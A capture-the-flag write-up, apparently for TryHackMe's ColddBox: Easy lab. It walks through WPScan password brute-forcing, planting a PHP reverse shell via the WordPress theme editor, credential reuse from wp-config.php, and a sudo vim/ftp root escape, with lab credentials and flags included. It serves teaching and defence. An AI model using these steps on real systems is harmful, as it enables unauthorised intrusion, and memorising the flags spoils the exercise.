---
title: "ColddBox: Easy"
description: "A WordPress 4.1.31 site leaks usernames through a hidden note, WPScan cracks the admin password, the theme editor provides a reverse shell, and reused credentials plus sudo GTFOBins finish the box."
difficulty: "Easy"
tags: ["TryHackMe", "VulnHub", "WordPress", "WPScan", "Reverse Shell", "Credential Reuse", "GTFOBins", "Privilege Escalation"]
date: "2026-10-30"
---

## Overview

ColddBox: Easy is a short WordPress boot-to-root box with a very readable chain. A hidden directory reveals staff names, WPScan brute-forces the administrator password, and the WordPress theme editor becomes a code-execution primitive. The resulting `www-data` shell can read `wp-config.php`, which contains a database password that the administrator also reused for their system account. Once logged in as `c0ldd`, a sudo entry for an ordinary binary such as `vim`, `chmod`, or `ftp` is enough to reach root with a GTFOBins trick.

The local room folder contains the Nmap scan, directory enumeration, both credential sets, the PHP reverse shell, and the two base64-encoded flags. The screenshots come from a public writeup because the local folder contains none; they are credited in the References section.

![ColddBox attack chain from WordPress to root](/assets/screenshots/colddbox/attack-chain.svg)

## Room Information

| Field | Value |
|-------|-------|
| Platform | TryHackMe / VulnHub |
| Room | ColddBox: Easy |
| Difficulty | Easy |
| Target | `10.48.178.25` at scan time (instance-specific) |
| Open ports | 80/TCP seen in the local scan; some versions also expose SSH on 4512 |
| Web stack | Apache 2.4.18, WordPress 4.1.31, Twenty Fifteen theme |
| Foothold | WordPress theme editor → PHP reverse shell |
| WP admin | `c0ldd:9876543210` |
| System / DB user | `c0ldd:cybersecurity` |
| Privilege escalation | Sudo GTFOBins (`vim`, `chmod`, or `ftp`) |
| User flag | `RmVsaWNpZGFkZXMsIHByaW1lciBuaXZlbCBjb25zZWd1aWRvIQ==` |
| Root flag | `wqFGZWxpY2lkYWRlcywgbcOhcXVpbmEgY29tcGxldGFkYSE=` |

## Enumeration

### Nmap

```bash
nmap -sV -sC -oN nmap.txt -Pn 10.48.178.25
```

```text
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: ColddBox | One more machine
|_http-generator: WordPress 4.1.31
```

The generator meta tag gives away the CMS and its exact version. WordPress 4.1.31 is old and, more importantly, the site is likely to have weak administrative credentials and editable theme files.

Some published versions of this machine also show SSH on the unusual port 4512. The local scan only found port 80, so this walkthrough focuses on the HTTP path, which is sufficient.

### Directory Enumeration

```bash
gobuster dir -u http://10.48.178.25 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
```

```text
hidden              (Status: 301) [--> http://10.48.178.25/hidden/]
wp-content          (Status: 301)
wp-admin            (Status: 301)
wp-includes         (Status: 301)
.htaccess           (Status: 403)
.htpasswd           (Status: 403)
server-status       (Status: 403)
```

The `hidden/` path is the interesting one. It contains a note from "Philip" telling c0ldd to send Hugo the password he changed. That gives three candidate usernames: **c0ldd**, **hugo**, and **philip**.

![The note in /hidden/ naming c0ldd, Hugo, and Philip](/assets/screenshots/colddbox/hidden-message.png)

### WPScan

WPScan confirms the WordPress version and enumerates users from author IDs:

```bash
wpscan --url http://10.48.178.25 -e vp,vt,u
```

```text
[+] WordPress version 4.1.31 identified (Insecure)
[+] WordPress theme in use: twentyfifteen
[+] User(s) Identified:
    c0ldd
    hugo
    philip
```

The note already suggested c0ldd was the administrator, so he is the logical first target for a password attack.

```bash
wpscan --url http://10.48.178.25 -U c0ldd -P /usr/share/wordlists/rockyou.txt
```

```text
[SUCCESS] - c0ldd / 9876543210
```

The local `wp.creds` file preserves the same result:

```text
c0ldd:9876543210
```

A simple sequential-digit password is weak, and WPScan's WordPress login attack finds it quickly.

## Initial Access — WordPress Theme Editor

Logging in at `/wp-login.php` with `c0ldd:9876543210` grants administrator access. An administrator can edit theme files from `Appearance → Theme Editor`, which is effectively a remote code editor for PHP files on the web server.

![WordPress appearance editor](/assets/screenshots/colddbox/wordpress-editor.png)

The local `php-reverse-shell.php` is the standard Pentestmonkey reverse shell. Set `$ip` to the attacking host and `$port` to the listener, then paste the payload into a theme template such as `404.php`, `single.php`, or the landing template. Different writeups use different templates; all work because WordPress executes the PHP file when the page is rendered.

![WordPress theme template list](/assets/screenshots/colddbox/wordpress-templates.png)

Start a listener and request a page that causes the edited template to run. For the 404 template, request a non-existent WordPress page such as `/?p=9999`; for the main template, reload the home page:

```bash
nc -lvnp 4444
curl 'http://10.48.178.25/?p=9999'
```

The callback arrives as `www-data`:

```text
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Stabilize the shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### Why the exploit works

The vulnerability is not a WordPress 0-day. It is an administrative feature used with compromised credentials: the theme editor writes attacker-controlled PHP into files that Apache executes. Any administrator account with editor rights can therefore turn a CMS login into operating-system command execution. Strong passwords and disabling theme editing in production prevent this chain.

## Privilege Escalation — www-data to c0ldd

The user flag is in `/home/c0ldd/user.txt`, but it is readable only by `c0ldd`. The WordPress password does not work for the system account. The next place to look is the CMS configuration:

```bash
grep -E "DB_(USER|PASSWORD|NAME|HOST)" /var/www/html/wp-config.php
```

```text
define('DB_NAME', 'colddbox');
define('DB_USER', 'c0ldd');
define('DB_PASSWORD', 'cybersecurity');
define('DB_HOST', 'localhost');
```

The local `user.creds` file records exactly this pair:

```text
c0ldd:cybersecurity
```

The database account mirrors the system username, so try the database password for the operating-system user:

```bash
su c0ldd
# Password: cybersecurity
cat /home/c0ldd/user.txt
```

```text
RmVsaWNpZGFkZXMsIHByaW1lciBuaXZlbCBjb25zZWd1aWRvIQ==
```

Decoded, this is the Spanish message:

```text
Felicidades, primer nivel conseguido!
```

### Why the pivot works

The WordPress administrator reused the database password for the OS account. The database credential was not a secret to anyone who had already compromised the web application, because `wp-config.php` is readable by `www-data`. Credential reuse turns one leaked password into access to a second, unrelated trust boundary.

## Privilege Escalation — c0ldd to root

Public writeups of this room show `sudo -l` allowing `c0ldd` to run several binaries as root, including:

```text
(root) /usr/bin/vim
(root) /bin/chmod
(root) /usr/bin/ftp
```

The local folder does not contain a `sudo -l` capture, but it does contain the successful root flag, and the public sources agree on these entries. Any of them can be abused through GTFOBins.

The simplest is `vim`:

```bash
sudo vim -c ':!/bin/sh'
```

Or interactively:

```bash
sudo /usr/bin/vim
# inside vim:
:!sh
```

An equally valid path is `ftp`, whose shell escape is:

```bash
sudo ftp
ftp> !/bin/bash
```

The result in either case is a root shell:

```text
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/root.txt
wqFGZWxpY2lkYWRlcywgbcOhcXVpbmEgY29tcGxldGFkYSE=
```

Decoded:

```text
¡Felicidades, máquina completada!
```

### Why the escalation works

`sudo` grants authority based on the binary, not on what that binary can do. Editors, pagers, compression tools, and FTP clients can all spawn shells or execute commands from inside their interfaces. Permitting any of them with `sudo` is effectively permitting a root shell unless the sudoers policy uses `NOEXEC` or a tightly restricted wrapper.

## Flags

TryHackMe asks for the flags in their encoded form, so both values are listed exactly as they appear in the local files. The decoded Spanish messages are included for context.

| Flag | Path | Encoded value | Decoded message |
|------|------|---------------|-----------------|
| User | `/home/c0ldd/user.txt` | `RmVsaWNpZGFkZXMsIHByaW1lciBuaXZlbCBjb25zZWd1aWRvIQ==` | `Felicidades, primer nivel conseguido!` |
| Root | `/root/root.txt` | `wqFGZWxpY2lkYWRlcywgbcOhcXVpbmEgY29tcGxldGFkYSE=` | `¡Felicidades, máquina completada!` |

## Commands Used

| Command | Purpose |
|---------|---------|
| `nmap -sV -sC -oN nmap.txt -Pn 10.48.178.25` | Identify Apache, WordPress, and the site title |
| `gobuster dir -u http://10.48.178.25 -w ...` | Discover `/hidden/` and WordPress paths |
| `wpscan --url http://10.48.178.25 -e vp,vt,u` | Confirm WordPress 4.1.31 and enumerate users |
| `wpscan --url http://10.48.178.25 -U c0ldd -P rockyou.txt` | Brute-force the WordPress admin password |
| `nc -lvnp 4444` | Catch the reverse shell |
| `python3 -c 'import pty; pty.spawn("/bin/bash")'` | Stabilize the shell |
| `grep DB_PASSWORD /var/www/html/wp-config.php` | Find the reused database password |
| `su c0ldd` | Log in with the reused credential |
| `cat /home/c0ldd/user.txt` | Read the user flag |
| `sudo -l` | List allowed root commands |
| `sudo vim -c ':!/bin/sh'` | Escape to a root shell via GTFOBins |
| `cat /root/root.txt` | Read the root flag |

## Lessons Learned

**Hidden notes are enumeration gold.** The `/hidden/` directory was not linked from the site. Directory brute forcing turned a small joke note into three usernames and a clear administrative target.

**Old CMS versions amplify weak passwords.** WordPress 4.1.31 is outdated, but the immediate issue was a sequential-digit admin password. A strong credential would have blocked the theme-editor path entirely.

**CMS admin can mean OS code execution.** The theme editor writes PHP that Apache executes. Disabling file editing in production (`DISALLOW_FILE_EDIT`) removes this entire class of post-login escalation.

**Password reuse crosses boundaries.** The WordPress database password was also the system password for c0ldd. Configuration files must be treated as credential stores and rotated independently from user accounts.

**sudo allowed binaries need careful review.** Editors and clients with shell escapes are root shells in disguise. Restrict them with `NOEXEC`, wrappers, or simply do not grant them.

## References

- [TryHackMe — ColddBox: Easy](https://tryhackme.com/room/colddboxeasy)
- [dvanmosselbeen — ColddBox: Easy writeup](https://dvanmosselbeen.github.io/TryHackMe_writeups/colddboxeasy/) — screenshots used in this post
- [Infosec Institute — ColddBox: Easy VulnHub CTF walkthrough](https://www.infosecinstitute.com/resources/capture-the-flag/colddbox-easy-vulnhub-ctf-walkthrough/)
- [The Tux Blog — ColddBox Writeup](https://tux.run/posts/ColddBox-Writeup/)
- [Vasanth Vanan — ColddBox Easy](https://vasanthvanan.github.io/tryhackme-writeups/easy/colddbox/)
- [GTFOBins — vim](https://gtfobins.github.io/gtfobins/vim/)
- [GTFOBins — ftp](https://gtfobins.github.io/gtfobins/ftp/)
- [Pentestmonkey — PHP Reverse Shell](https://github.com/pentestmonkey/php-reverse-shell)
